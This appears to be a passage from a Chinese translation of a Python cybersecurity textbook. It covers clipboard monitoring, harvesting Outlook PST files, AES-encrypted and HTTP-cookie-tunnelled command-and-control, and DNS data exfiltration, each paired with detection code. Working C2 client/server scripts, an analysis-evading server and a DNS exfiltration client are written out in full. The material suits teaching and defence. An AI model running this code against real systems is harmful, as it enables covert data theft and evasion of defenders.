上一节中的 `ModifyClipboard` 代码示例使用无限循环来监控剪贴板内容的变化。

虽然这是一种选择，但这并不是实现此目标的最佳方式。Windows使用消息来通知应用程序全局事件（如系统剪贴板的更改）。通过创建一个窗口并订阅此消息源，应用程序可以在剪贴板内容更改时收到通知，而不是不断轮询它。监听消息需要一个窗口，该窗口由 `createWindow` 函数创建。请注意，此函数包含一个名为 `lpfnWndProc` 的变量，它指向代码中的 `processEvent` 函数。然后，可以使用此窗口的句柄调用 `ctypes.windll.user32` 模块中的 `AddClipboardFormatListener` 来设置监听器。调用 `PumpMessages` 然后处理消息，并将任何接收到的消息发送到 `processEvent` 函数。

## 处理剪贴板消息

`AddClipboardFormatListener` 函数将窗口添加到接收有关剪贴板操作消息的窗口列表中。相关的Windows消息称为 `WM_CLIPBOARDUPDATE`，它包含四个字段：

- `hwnd`：接收消息的窗口的句柄
- `msg`：`WM_CLIPBOARDUPDATE` 的消息代码（0x031D 或 797）
- `wparam`：未使用，应为零
- `lparam`：未使用，应为零

`MonitorClipboard` 中的 `processEvent` 函数将接收这四个参数，但只需要消息代码。如果代码等于 `0x031D`，则剪贴板的内容已被修改。

## 识别剪贴板所有者

修改剪贴板的内容需要调用 `EmptyClipboard`，该函数将调用它的窗口指定为新的剪贴板所有者。调用 `GetClipboardOwner` 将返回新所有者窗口的句柄。

## 运行代码

要测试代码，请在一个终端窗口中运行 `MonitorClipboard` 代码。在第二个窗口中，运行 `ModifyClipboard` 代码，并复制一个会导致剪贴板内容发生变化的地址。

理想情况下，`MonitorClipboard` 代码应显示修改了代码的进程名称（即 `ModifyClipboard` 进程）。然而，在某些情况下，`GetClipboardOwner` 函数会失败。

如果出现这种情况，代码将打印 `Clipboard modified by unknown process`。这种情况自动被视为可疑，因为合法访问剪贴板的应用程序（浏览器、文本编辑器等）不会导致此失败。

## 电子邮件收集

对于在目标环境中收集情报的攻击者来说，电子邮件可能是一个宝库。电子邮件账户通常包含敏感信息，并能深入了解用户的通信内容，从而为鱼叉式网络钓鱼攻击提供信息。

虽然现在许多人使用网络邮件服务，但桌面电子邮件应用程序仍然很常见。这些电子邮件客户端通常会缓存电子邮件数据以供离线使用，这使得拥有目标系统访问权限的攻击者可以获取这些数据。

## 收集本地电子邮件数据

Microsoft Outlook 是一个广泛使用的电子邮件客户端。该软件使用两种相关的文件格式来缓存电子邮件数据：

- **Outlook 数据文件 (PST)：** 用于存储备份电子邮件
- **离线 Outlook 数据文件 (OST)：** 用于提供对电子邮件的离线访问

能够访问这些本地电子邮件缓存的攻击者可以搜索其内容，寻找敏感且有价值的信息。

## LocalEmailFiles.py

```python
from libratom.lib.pff import PffArchive

filename = "sample.pst"
archive = PffArchive(filename)

for folder in archive.folders():
    if folder.get_number_of_sub_messages() != 0:
        for message in folder.sub_messages:
            print("Sender: %s" % message.get_sender_name())
            print("Subject: %s" % message.get_subject())
            print("Message: %s" %
message.get_plain_text_body())
```

代码示例 `LocalEmailFiles.py` 旨在提取和分析 Outlook PST 文件的内容。Outlook 文件通常位于 `C:\Users\<username>\Documents\Outlook Files`。

## 访问本地电子邮件缓存

Microsoft 文档记录了 Outlook 的 OST 和 PST 文件格式。虽然可以编写解析器来读取它们，但 Python 的 `libratom` 模块提供了一个现成的解析器。安装 `libratom` 需要安装 Microsoft Visual C++ 构建工具，具体说明请参阅 `libratom` 文档（[https://github.com/libratom/libratom#windows-environment-setup](https://github.com/libratom/libratom#windows-environment-setup)）。

在 `PFFArchive` 实例中打开 PST 或 OST 文件后，可以轻松搜索其内容。`folders` 函数为存档中的文件夹创建一个迭代器，对于每个文件夹，可以使用 `sub_messages` 遍历其内容。

`LocalEmailFiles` 使用 `libratom` 从存档中的每封电子邮件中提取以下字段：

- 发件人姓名
- 主题
- 纯文本正文

这些提供了邮件的高级概览，并能够确定其是否包含感兴趣的数据。`PFFArchive` 还提供了提取邮件 HTML 正文、附件和其他字段的功能。

## 运行代码

由于此代码旨在从 PST 文件中提取数据，因此在系统上拥有一个 PST 文件会很有帮助。文件 `sample.pst` 提供了一个简单的示例。

将 `filename` 设置为指向 PST 文件后，运行代码应产生类似于以下结果：

```
>python LocalEmailFiles.py
Sender: Howard Poston
Subject: Test
Message: b'This is a test\r\n'
```

如图所示，此电子邮件存档包含一封测试电子邮件。但是，其他 PST 文件可能包含对攻击者有价值的数据。

## 防范电子邮件收集

本地电子邮件缓存是某些电子邮件客户端工作方式的重要组成部分。例如，Outlook 创建 OST 文件以避免需要不断从服务器获取电子邮件，并提供对邮件的离线访问。

这使得保护这些电子邮件文件中包含的数据免受恶意收集变得困难。管理风险的一种方法是确保系统上不存在未知的电子邮件存档。

## FindEmailArchives.py

```python
import glob, os
from zipfile import ZipFile
from sys import platform

def findFiles(extensions):
    files = []
    for ext in extensions:
        if platform == "win32":
            pattern = r"~\**\*."+ext
        else:
            pattern = r"~/**/*."+ext
        pattern = os.path.expanduser(pattern)
        f = glob.glob(pattern,recursive=True)
        if ext in archiveFiles:
            for a in f:
                if searchArchiveFile(a):
                    files.append(a)
        else:
            files += f
    return files

archiveFiles = ["zip"]
def searchArchiveFile(filename):
    try:
        for file in ZipFile(filename,"r").namelist():
            email = True in [file.endswith(ext) for ext in emailFiles]
            if email:
                return True
    except:
        return False
    return False

emailFiles = ["pst","ost"]
extensions = emailFiles+archiveFiles
print(findFiles(extensions))
```

代码示例 `FindEmailArchives.py` 旨在实现此目的。它查找以 Outlook 电子邮件存档扩展名（`.pst` 和 `.ost`）结尾的文件，以及可能包含这些文件的存档文件（如 ZIP 文件）。

## 识别电子邮件缓存

在前面的章节中，我们使用 `os.walk` 在文件系统中搜索符合特定条件的文件。然而，这不是唯一的选择。此代码示例使用 Python 的 `glob` 库来查找符合特定模式的文件。

`glob` 模块旨在使用与 Unix shell 相同的规则执行路径扩展；但是，它也适用于 Windows 系统。像 `c:\**\*.txt` 这样的模式将匹配 Windows 系统 `c:\` 驱动器上的任何 `.txt` 文件（如果在 `glob` 中启用了递归）。`\**\` 匹配任何目录列表，而 `*.txt` 匹配文件名。

调用 `glob.glob(pattern, recursive=True)` 将搜索任何匹配指定模式的文件并返回其完整路径。在这种情况下，`findFiles` 函数使用路径扩展将 `~` 转换为 `C:\Users\<username>` 或 `/home/<username>/`（取决于操作系统），并在用户主目录的内容中搜索电子邮件存档。对模式进行轻微修改可以允许搜索整个系统，但可能需要更长的时间。

## 搜索存档文件

使用 `glob.glob` 可以轻松找到未压缩的 PST 和 OST 文件，但这些文件也可能包含在存档文件中。`searchArchiveFile` 函数也会搜索 ZIP 存档的内容以查找这些文件。

Python 的 `zipfile` 库使得可以使用 `namelist` 函数查看 ZIP 存档的内容。然后可以搜索生成的文件列表，查看它们是否以 `.ost` 或 `.pst` 结尾。

代码 `[file.endswith(ext) for ext in emailFiles]` 根据文件是否以 `extensions` 中的每个扩展名结尾，生成一个由 `True` 和 `False` 组成的列表。通过询问列表中是否存在 `True`，代码确定文件名是否以这些扩展名中的任何一个结尾。如果 ZIP 存档中的任何文件是 OST 或 PST 文件，则该存档将包含在包含电子邮件存档的函数列表中。

## 运行代码

与前面的示例一样，如果用户帐户包含 OST 或 PST 文件，此代码效果最佳。如果是这样，请为该文件创建一个 ZIP 存档，并将其存储在用户主目录内的某个位置。

使用 `python FindEmailArchives.py` 运行代码，应产生与以下类似的结果：

```
>python FindEmailArchives.py
Email archives:
    C:\Users\hepos\Documents\Outlook Files\user@domain.com.pst
    C:\Users\hepos\Documents\Outlook Files\Outlook.pst
    C:\Users\hepos\Documents\Outlook Files\user@domain.com.zip
```

如图所示，代码在系统上找到了两个 PST 文件以及一个从第一个 PST 创建的 ZIP 压缩包。识别系统上 Outlook 电子邮件存档的存在并不能保护它们免受攻击者的滥用。然而，这有助于确保备份文件不会被忽视，并意外地放置在使其面临风险的位置。

## 总结

访问目标系统可以获取其包含的大量数据。本章探讨了如何将 Python 应用于情报收集任务。本章前半部分讨论了系统剪贴板、如何使用 Python 访问和修改其数据，以及防范这些威胁的挑战。本章其余部分讨论了本地电子邮件缓存（如 Microsoft Outlook 创建的缓存），以及如何使用 Python 从这些文件中发现和提取数据。

## 建议练习

- 1. `ModifyClipboard` 在系统剪贴板中查找电子邮件地址，并将其替换为攻击者的电子邮件地址。修改代码以查找具有特定域名的电子邮件，并将其替换为相似的地址。
- 2. 更改 `ModifyClipboard` 的代码，以查找并替换剪贴板上的不同类型数据。
- 3. 编辑 `MonitorClipboard`，以便在剪贴板被可疑进程修改时提取并打印其当前内容。
- 4. `LocalEmailFiles` 不会递归搜索 PST 文件中的子文件夹。修改代码以实现此功能。
- 5. 编辑 `LocalEmailFiles`，使其像 `FindEmailArchives` 一样在文件系统上查找电子邮件存档，而不是搜索用户指定的文件。
- 6. 目前，`FindEmailArchives` 仅支持 ZIP 压缩包。更新代码以包含 TAR 文件。

# 第 11 章
实现命令与控制

渗透测试活动的一个主要目标是让测试人员在目标系统上获得立足点。然而，测试人员仍然处于网络之外，需要一种方法与他们位于网络内部的恶意软件和其他工具进行通信。

命令与控制通道通过网络提供这些远程管理能力。MITRE ATT&CK 框架的命令与控制战术包含 16 种用于构建和隐藏此通道的技术，如图 11.1 所示。

![](img/9ee6ebb7ef7c03336437471946d072b1_201_0.png)

图 11.1：MITRE ATT&CK：命令与控制

如果防御者能够读取命令与控制数据，那么检测和清除攻击者在目标环境中的立足点就会容易得多。两种防范方法是使命令与控制数据不可读，以及使其难以被发现。本章通过 MITRE ATT&CK 的加密通道和协议隧道技术探讨了这两种方法。

本章的代码示例存档可在 [https://www.wiley.com/go/pythonforc cybersecurity](https://www.wiley.com/go/pythonforc cybersecurity) 找到，包含以下示例代码文件：

- EncryptedChannelClient.py
- EncryptedChannelServer.py
- DetectEncryptedTraffic.py
- ProtocolTunnelingClient.py
- ProtocolTunnelingServer.py
- ProtocolDecoder.py

## 加密通道

加密是保护敏感数据免受窃听的最有效方式。使用强加密算法加密的数据，对于没有必要密钥的人来说是不可读的。虽然这是保护数据免受攻击者侵害的资产，但加密也可以成为攻击者的宝贵工具。命令与控制通信包含敏感数据，这些数据可能使防御者更容易确定入侵的范围并将其从系统中清除。通过加密命令与控制流量，攻击者使这一过程变得困难得多。

## 通过加密通道进行命令与控制

任何命令与控制通道都需要一个客户端和一个服务器，它们知道如何正确访问和解析发送给它们的数据，并发送响应。在这种情况下，通信双方都需要知道服务器 IP 和端口、在哪里查找加密数据、使用的加密算法以及用于加密的密钥。在本练习中，我们将使用以下选项：

- **服务器 IP：** `Localhost`
- **服务器端口：** `1337`
- **数据位置：** 在 TCP 数据包的有效载荷中
- **加密算法：** 高级加密标准（AES）的密码块链接（CBC）模式
- **加密密钥：** `Sixteen byte key`

掌握这些信息后，我们就可以建立一个加密的命令与控制通道。

### 加密通道客户端

加密通道客户端将嵌入在恶意软件中，使其能够与攻击者控制的服务器进行通信。客户端发起加密连接，因为服务器不太可能知道将流量发送到哪里（IP、端口等），并且许多防火墙会阻止入站连接。

### EncryptedChannelClient.py

```python
import socket, os
from Crypto.Cipher import AES

host = "127.0.0.1"
port = 1337

key = b"Sixteen byte key"

def encrypt(data,key,iv):
    # Pad data as needed
    data += " "*(16 - len(data) % 16)
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.encrypt(bytes(data,"utf-8"))

message = "Hello"

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.connect((host,port))
    iv = os.urandom(16)
    s.send(iv)
    s.send(bytes([len(message)]))
    encrypted = encrypt(message,key,iv)
    print("Sending %s" % encrypted.hex())
    s.sendall(encrypted)
```

代码示例 `EncryptedChannelClient.py` 使用 Python 的 socket 库在端口 1337 上发送消息。通过使用 `with socket.socket(...) as s` 代码模式，代码将在完成使用后自动关闭套接字。创建套接字实例 `s` 后，使用 connect 命令设置该套接字以向特定的服务器 IP 和端口发送消息。

AES 是一种分组密码，这意味着它以固定大小的块（128 位）加密和解密数据。为了允许多个块的加密，需要分组密码操作模式，例如 CBC 模式。

CBC 模式需要一个 16 字节的初始化向量（IV）。此值对于每次通信必须是唯一的，并且不是秘密值。`EncryptedChannelClient` 使用 Python 的 `os.urandom` 生成此值，然后通过套接字发送出去。

接下来，代码发送加密数据的长度。如前所述，AES 加密固定大小的块，这意味着长度不是 128 位整数倍的明文必须填充到该长度。在通道中发送加密数据的长度使得服务器可以去除此填充。

最后，代码在发送之前使用 `encrypt` 函数加密消息。此函数用空格字符将消息填充到所需长度，在 `cipher` 中初始化一个新的 AES 实例，然后调用 `cipher.encrypt` 加密数据。`main` 函数中的 `sendall` 命令随后通过套接字将此数据发送到服务器。

### 加密通道服务器

连接的服务器端必须能够逆转客户端采取的每个操作。服务器将接收三部分数据：

- 初始化向量
- 消息长度
- 加密的消息

服务器必须能够使用 IV 和预共享密钥解密消息，然后使用提供的消息长度去除消息中的填充。

### EncryptedChannelServer.py

```python
import socket
from Crypto.Cipher import AES

host = "127.0.0.1"
port = 1337

key = b"Sixteen byte key"

def decrypt(data,key,iv):
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.decrypt(data)

with socket.socket(socket.AF_INET,socket.SOCK_STREAM) as s:
    s.bind((host,port))
    s.listen()
    conn,addr = s.accept()
    with conn:
        iv = conn.recv(16)
        length = conn.recv(1)   # Assumes short messages
        data = conn.recv(1024)
        while True:
            d = conn.recv(1024)
            if not d:
                break
            data += d
        plaintext = decrypt(data,key,iv).decode("utf-8")
        [:ord(length)]
        print("Received: %s"% plaintext)
```

代码示例 `EncryptedChannelServer.py` 完成了此任务。与客户端代码一样，它使用 Python 的 `socket` 库访问端口。但是，它使用 `bind` 和 `listen` 命令监听端口，而不是像客户端那样尝试连接到远程端口。一旦开始监听，它就使用 `accept` 命令开始通过连接接收数据。

服务器确切知道客户端将发送什么，并从通道中分三块读取数据：

- 一个 16 字节的 IV

## 运行代码

客户端代码设计为使用 `socket` 库连接到远程端口。如果该端口上没有应用程序监听，连接将被拒绝，代码将失败。因此，客户端启动时服务器需要正在运行。

在一个终端窗口中启动服务器代码。然后，在第二个窗口中运行客户端代码。

两个终端窗口都应输出内容。服务器窗口应显示以下内容：

```
>python EncryptedChannelServer.py
Received: Hello
```

这是客户端发送的消息。客户端代码应产生类似以下的输出：

```
>EncryptedChannelClient.py
Sending 26a4f2355dc86825ec129c70a66941f8
```

这里，我们看到一个十六进制编码的值被发送到服务器。在此打印消息中需要某种形式的编码，因为密文通常包含不可打印字符。然而，服务器接收的是原始字节，而非编码数据。

这两个 Python 脚本在客户端和服务器之间实现了一个加密的命令与控制通道。但是，在此代码中使用 AES（一种对称加密算法）并非最佳选择。AES 使用相同的密钥进行加密和解密，这意味着分析客户端代码（位于目标系统上）会揭示加密密钥，并允许解密命令与控制流量。

更好的选择是使用非对称加密算法，它使用公钥进行加密，私钥进行解密。虽然客户端的私钥可能因恶意软件分析而暴露，从而允许解密从服务器到客户端的消息，但发送到服务器的任何数据都将受到服务器私钥的保护。

## 检测加密的 C2 通道

上一节中的代码段使用 AES 在客户端和服务器之间建立加密通道。即使防御者识别出命令与控制流量，没有解密密钥也无法读取它。

然而，了解存在加密的命令与控制通道可以帮助防御者识别系统上是否存在恶意软件。如果恶意软件使用对称加密且密钥嵌入在恶意软件中，则流量解密可能是可行的。

### DetectEncryptedTraffic.py

```python
from scapy.all import *
from pandas import Series
from scipy.stats import entropy

def calcEntropy(data):
    b = bytearray(data)
    s = Series(b)
    counts = s.value_counts()
    return entropy(counts)

entropyThreshold = 2.5
def processPayloads(p):
    if not p.haslayer(Raw):
        return
    load = p[Raw].load
    e = calcEntropy(load)
    if e>= entropyThreshold and len(load) % 16 == 0:
        print("Potentially encrypted data detected with entropy %f" % e)
        print("\t%s" % load.hex())
    return

sniff(offline="EncryptedChannel.pcapng",prn=processPayloads
)
```

代码示例 `DetectEncryptedTraffic.py` 旨在识别系统上的加密命令与控制流量。通过计算流量的熵并与阈值进行比较，该脚本可以识别可能是加密的数据。

## 执行熵计算

熵是衡量数据样本中随机性的指标。对于真正随机的数据，一个字节具有特定值的概率是 1/256。对于结构化数据，如英文文本，某些字节的概率远高于其他字节。

熵计算衡量的是某些值被观察到出现的速率与其预期概率之间的偏差。由于加密数据本质上是随机的，而未加密数据则不是，因此熵可用于识别网络流量中潜在的加密数据。

`calcEntropy` 函数使用 `pandas` 和 `scipy` 库来计算字节数组的熵。`pandas` 库的 `Series` 类包含一个 `value_counts` 函数，用于计算序列中每个值的出现次数。这可用于计算每个潜在字节值（0–255）的出现次数。

在 `scipy.stats` 中，`entropy` 函数将接受这些值计数并计算观测数据的熵。熵越高，数据越随机。

## 检测加密流量

有了计算熵的能力，我们可以测试网络流量携带的数据是否看起来是随机的。由于之前的代码示例将加密数据嵌入到 TCP 数据包的有效载荷中，我们提取相同的有效载荷并计算其熵。

`processPayloads` 函数有两个标准来确定数据包的有效载荷是否可能已加密：

- 数据的熵超过给定阈值。
- 数据的长度是 16 字节的倍数。

第二个标准利用了 AES 是分组密码的事实。AES 以 16 字节的块加密数据，因此任何具有不同块长度的数据都不可能是 AES 密文。虽然这特定于 AES，但它有助于区分 AES 加密数据和其他随机数据。

## 运行代码

Wireshark 数据包捕获文件 `EncryptedChannel.pcapng` 包含运行 `EncryptedChannelClient` 和 `EncryptedChannelServer` 时的流量捕获。`DetectEncryptedChannel` 目前使用 `sniff` 离线处理此文件。运行代码应产生以下结果：

```
>python DetectEncryptedTraffic.py
Potentially encrypted data detected with entropy 2.685945
    7ee8fededb24178bb01a02a65622c9db
Potentially encrypted data detected with entropy 2.599302
    ab74717a194d54b9f8cb3e6262b71519
```

如图所示，分析流量捕获识别出两块潜在的加密数据。在这两种情况下，计算出的熵都相对较高（超过 2.5）。这结合数据的长度（两种情况下均为 16 字节），表明它可能是加密的。

虽然此代码能够识别加密的流量流，但大多数互联网流量都是加密的，这会产生大量的误报检测。此技术应与其他分析方法结合使用，例如查找通常不连接到网络的进程的网络流量。

## 协议隧道

数据加密通过使命令与控制流量对防御者不可读来保护其免受窃听。另一种方法是隐藏流量，使其首先难以被攻击者检测到。

这就是协议隧道所采用的方法。命令与控制流量被隐藏在另一个协议的流量中。要分析命令与控制流量，防御者需要识别其存在并确定如何提取和处理嵌入的流量。

## 通过协议隧道进行命令与控制

协议隧道旨在将命令与控制数据偷偷绕过网络防御。为此，它必须使用一个被允许通过公司防火墙且足够常见以不引起怀疑的网络协议。

HTTP(S) 协议满足这两个标准，并且还提供了充足的空间在看似合法的流量中隐藏数据。HTTP 请求包括各种可选标头，可用于在 HTTP 流量中携带命令与控制数据。HTTP 响应是网页，这也为嵌入数据或其他恶意内容提供了充足的空间。

## 协议隧道客户端

HTTP 协议有几个可选标头。已知一些恶意软件变种（如 CozyCar）使用 HTTP 标头来携带命令与控制数据。

CozyCar (https://attack.mitre.org/software/S0046/) —— 以及许多网站 —— 使用 HTTP Cookie 字段来携带敏感数据。此字段旨在携带用户身份验证信息（通常是加密和编码的），这意味着在此字段中看到随机的编码数据一点也不可疑。

### ProtocolTunnelingClient.py

```python
import requests
from base64 import b64encode,b64decode

def C2(url,data):
    response = requests.get(url,headers={'Cookie':
    b64encode(data)})
    print(b64decode(response.content))

url = "http://127.0.0.1:8443"
data = bytes("C2 data","utf-8")
C2(url,data)
```

所示的 `ProtocolTunnelingClient.py` 代码示例旨在使用 Cookie 字段进行协议隧道。Cookie 字段包含使用 Base64 编码的数据。

Python 的 requests 库使得生成 HTTP 请求和解析响应变得容易。该库的 `get` 函数向特定 URL 发送 HTTP GET 请求，HTTP 标头可以通过将名称-值对的 Python 字典传递给 `headers` 变量来定义。

`get` 函数返回服务器发送的响应。在这种情况下，HTTP 服务器在 HTTP 响应的正文中嵌入了 Base64 编码的数据。

## 协议隧道服务器

协议隧道服务器需要接收并处理客户端发送的数据，并发送响应。在这种情况下，它需要访问并解码HTTP Cookie中包含的数据，然后在HTTP响应体中发送编码后的响应。

## ProtocolTunnelingServer.py

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from base64 import b64decode, b64encode

class C2Server(BaseHTTPRequestHandler):
    def do_GET(self):
        # Parse headers
        data = b64decode(self.headers["Cookie"]).decode("utf-8").rstrip()
        print("Received: %s" % data)
        if data == "C2 data":
            response = b64encode(bytes("Received", "utf-8"))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(response)
        else:
            self.send_error(404)

if __name__ == "__main__":
    hostname = ""
    port = 8443
    webServer = HTTPServer((hostname, port), C2Server)
    try:
        webServer.serve_forever()
    except KeyboardInterrupt:
        pass
    webServer.server_close()
```

代码示例 `ProtocolTunnelingServer.py` 实现了连接的服务端。虽然这段代码比客户端更复杂，但它利用了Python库来实现一个功能完整的HTTP服务器。

`http.server` 库使得用几行代码创建HTTP服务器成为可能。主要要求是创建一个服务器类，该类定义了服务器在收到不同类型请求时应执行的操作。

在本例中，协议隧道客户端被设计为使用HTTP GET请求发送命令与控制流量。为了处理这些请求，HTTP服务器必须定义一个 `do_GET` 函数。

在 `C2Server` 的 `do_GET` 函数中，可以使用 `self` 变量访问HTTP请求的各个组成部分。访问 `self.headers` 中与键 `Cookie` 关联的值，即可获取客户端发送的Base64编码值。然后，服务器可以对该值进行解码和处理。

该服务器旨在保护自身免受安全研究人员的分析，这些研究人员可能会发送请求以查看服务器的响应。如果命令与控制请求不符合特定标准（本例中为包含短语 `C2 data`），服务器将返回404错误，而不是其正常响应。

有效的请求将收到200响应，表示请求成功。此响应的内容包括来自服务器的Base64编码确认信息。

## 运行代码

客户端和服务端代码目前设置为在同一系统上运行，`url` 的值设置为回环地址。首先，在不同的终端中启动服务器，然后启动客户端。

客户端和服务器都会向对方发送消息。服务器窗口应显示以下输出：

```
>python ProtocolTunnelingServer.py
Received: C2 data
127.0.0.1 - - [15/Sep/2021 18:31:15] "GET / HTTP/1.1" 200 -
```

这两行输出包括服务器从客户端接收的数据（`C2 data`）以及传递该数据的HTTP请求记录。然后服务器发送一个响应，该响应显示在客户端的输出中。

```
>python ProtocolTunnelingClient.py
b'Received'
```

通过将命令与控制数据嵌入HTTP流量中，客户端和服务器使其比简单地放置在TCP有效负载中（如前面的示例）更难被检测到。这使得防御者更难使用命令与控制数据来识别和调查潜在的恶意软件感染。

## 检测协议隧道

协议隧道的目标是向防御者隐藏网络流量。这使得检测和分析此流量变得更加困难。

然而，如果对隧道数据的格式有所了解，就有可能找到“看起来正确”的数据。例如，Base64编码算法在恶意软件命令与控制通信中很常见，因为它有助于保护数据免受基于模式匹配的检测。通过在不应出现的地方寻找Base64编码的数据，就有可能检测到协议隧道。

### ProtocolDecoder.py

```python
from scapy.all import *
from scapy.layers.http import *
from base64 import b64decode

b64regex = b"[A-Za-z0-9+/=]+"
def extractData(data):
    data = data.rstrip()
    matches = re.findall(b64regex, data)
    for match in matches:
        if len(match) == 0:
            continue
        try:
            if not len(match) % 4 == 0:
                padnum = (4 - len(match) % 4) % 4
                match += b"=" * padnum
            decoded = b64decode(match).decode("utf-8")
            if len(decoded) > 5 and decoded.isprintable():
                print("Decoded: %s" % decoded)
        except:
            continue

def extractHTTP(p):
    fields = None
    if p.haslayer(HTTPRequest):
        fields = p[HTTPRequest].fields
    else:
        fields = p[HTTPResponse].fields
    for f in fields:
        data = fields[f]
        if isinstance(data, str):
            extractData(data)
        elif isinstance(data, dict):
            for d in data:
                extractData(data[d])
        elif isinstance(data, list) or isinstance(data, tuple):
            for d in data:
                extractData(d)

def extractRaw(p):
    extractData(p[Raw].load)

def analyzePackets(p):
    if p.haslayer(HTTPRequest) or p.haslayer(HTTPResponse):
        p.show()
        extractHTTP(p)
    elif p.haslayer(Raw):
        extractRaw(p)

sniff(prn=analyzePackets)
```

代码示例 `ProtocolDecoder.py` 使用此技术来检测协议隧道。通过在各种数据包字段中搜索Base64编码的数据，它可以找到并解码隐藏的命令与控制流量。

## 提取字段数据

协议隧道的一个优势在于，数据可以隐藏在合法协议中的多种不同位置。由于潜在位置数量众多，这可能使检测协议隧道变得困难。

`ProtocolDecoder` 旨在查看HTTP流量和数据包有效负载中的Base64编码数据。使用 `scapy`，可以遍历HTTP请求或响应的字段。然后，可以使用Python的 `isinstance` 函数来确定字段中数据的类型，从而将其内容提取为字符串。

## 识别编码数据

在Python中识别数据是否为Base64编码的最佳方法是尝试解码它。如果是，它将成功解码。如果不是，将抛出异常。

然而，并不能保证特定字段中的所有数据都是Base64编码的。为了避免遗漏编码数据，`extractData` 函数使用一个与Base64编码数据匹配的正则表达式来从字段中提取所有匹配项。然后可以使用Base64对这些匹配项进行解码。

最后一步，`extractData` 函数假设编码数据由可打印文本组成。如果是，则打印数据。否则，将其作为误报拒绝。

## 运行代码

`ProtocolDecoder` 旨在识别 `ProtocolTunnelingClient` 和 `ProtocolTunnelingServer` 执行的协议隧道。但是，`scapy` 的 `sniff` 函数无法处理流经回环适配器的流量。

这意味着 `ProtocolTunnelingClient` 和 `ProtocolTunnelingServer` 必须在不同的系统（或两个虚拟机）上运行，因此请相应地更新客户端代码中的IP地址。在启动它们之前，在这两个系统之一上运行 `ProtocolDecoder`。

服务器和客户端代码应产生与上一节相同的输出。`ProtocolDecoder` 的输出应类似于以下内容：

```
>python ProtocolDecoder.py
Decoded: C2 data
Decoded: Received
```

这是协议隧道客户端和服务器发送的两条消息。`ProtocolDecoder` 脚本成功地从HTTP流量中隐藏的位置识别并提取了这些编码数据。

## 总结

命令与控制通道使攻击者能够在目标环境中远程与其恶意软件交互。然而，攻击的成功可能取决于防止或延迟防御者发现此通道。

本章演示了使用Python代码创建和检测命令与控制流量的几种方法。前半部分探讨了使用加密来对抗分析，而后半部分的示例则实现并检测了用于命令与控制的协议隧道。

## 建议练习

- 1. 修改 `EncryptedChannelClient` 和 `EncryptedChannelServer` 以使用非对称加密算法（例如RSA）。
- 2. 重写 `ProtocolTunnelingClient` 和 `ProtocolTunnelingServer` 以通过不同的网络协议进行隧道传输。

# 第12章
数据窃取

数据窃取是许多网络攻击活动的主要——如果不是首要——目标。在前面的章节中，我们讨论了收集大量对攻击者有价值数据的方法。

然而，能够访问目标网络内部的数据，与能够在不被检测的情况下将数据传出网络的能力是不同的。这正是MITRE ATT&CK框架中“数据窃取”战术的重点，如[图12.1](#figure-12-1)所示。

![](img/9ee6ebb7ef7c03336437471946d072b1_219_0.png)

数据窃取可以通过几种不同的方式实现，并且这些方式与上一章的命令与控制通道存在显著重叠。在本章中，我们将探讨如何使用Python通过替代协议和非应用层协议进行数据窃取。

本章的代码示例存档可在[https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity)找到，包含以下示例代码文件：

- DNSExfiltrationClient.py
- DNSExfiltrationServer.py
- DetectAlternativeProtocol.py
- NonApplicationClient.py
- NonApplicationServer.py
- DetectNonApplicationProtocol.py

## 替代协议

网络协议被设计用于不同的目的。一些协议，如HTTP和SMTP，旨在在系统之间传输数据，使其成为数据窃取的合理选择。其他协议，如ICMP和DNS，旨在通过传输错误消息或将域名转换为IP地址来使互联网正常工作。

然而，虽然像DNS这样的协议并非为数据传输而设计，但这并不意味着它们不能被这样使用。通过这些替代协议之一执行数据窃取，可以让攻击者避开专注于“传统”数据传输协议的工具和防御者的检测。

## 通过替代协议进行数据窃取

DNS可以成为一种良好的数据窃取协议，原因有几个。DNS流量对互联网的运行至关重要，因此通常允许其通过企业防火墙。此外，DNS请求被路由到由域名所有者选择的DNS服务器，确保与攻击者控制的域名相关的请求会发送到攻击者控制的服务器。

数据窃取——以及命令与控制——可以通过在请求或回复中嵌入数据，或在响应中嵌入命令来通过DNS执行。DNS的设计甚至意味着不同的请求可以针对共享同一攻击者控制的DNS服务器的不同域名。

## 替代协议客户端

实现数据窃取系统需要客户端和服务器代码。客户端的作用是以一种不显眼的方式将窃取的数据嵌入到数据包中。

### DNSExfiltrationClient.py

```python
from scapy.all import *
from base64 import b64encode

ip = ""
port = 13337
domain = "google.com"

def process(response):
    if response.haslayer(DNS) and response[DNS].ancount > 0:
        code = str(response[DNS].an.rdata)[-1]
        if int(code) == 1:
            print("Received successfully")
        elif int(code) == 2:
            print("Acknowledged end transmission")
        else:
            print("Transmission error")

def DNSRequest(subdomain):
    global domain
    d = bytes(subdomain + "." + domain, "utf-8")
    query = DNSQR(qname=d)
    p = IP(dst=bytes(ip, "utf-8")) / UDP(dport=port) / DNS(qd=query)
    result = sr1(p, verbose=False)
    process(result)

chunkLength = 12
def sendData(data):
    for i in range(0, len(data), chunkLength):
        chunk = data[i:min(i + chunkLength, len(data))]
        print("Transmitting %s" % chunk)
        encoded = b64encode(bytes(chunk, "utf-8"))
        print(encoded)
        encoded = encoded.decode("utf-8").rstrip("=")
        DNSRequest(encoded)

data = "This is data being exfiltrated over DNS"
sendData(data)
data = "R"
sendData(data)
```

代码示例`DNSExfiltrationClient.py`使用DNS查找中的主机名进行数据窃取。虽然所有请求都发送到同一个基础域名，但它们具有不同的子域名，其中包含窃取的数据。

在这种情况下，要发送的消息被分成12个字符的块，并进行Base64编码。然后，客户端使用`scapy`构建一个包含每个编码块的DNS请求，将其发送出去，并接收服务器的响应。然后处理此响应以确定服务器对传输消息的响应。此响应编码在服务器响应中发送的IP地址的最后一个八位字节中。

此程序的主要功能通过该通道发送两条消息。第一条包含要发送的数据（`This is data being exfiltrated over DNS`）。第二条消息是字母R，表示数据窃取已完成。

## 替代协议服务器

在此示例中，客户端使用DNS请求发送数据，并在响应中接收服务器的确认消息。相应的服务器代码需要能够解析DNS请求主机名中发送的消息，并发送适当的响应。

### DNSExfiltrationServer.py

```python
from scapy.all import *
import socket
from base64 import b64decode
from time import sleep

port = 13337

def sendResponse(query, ip):
    question = query[DNS].qd
    answer = DNSRR(rrname=question.qname, ttl=1000, rdata=ip)
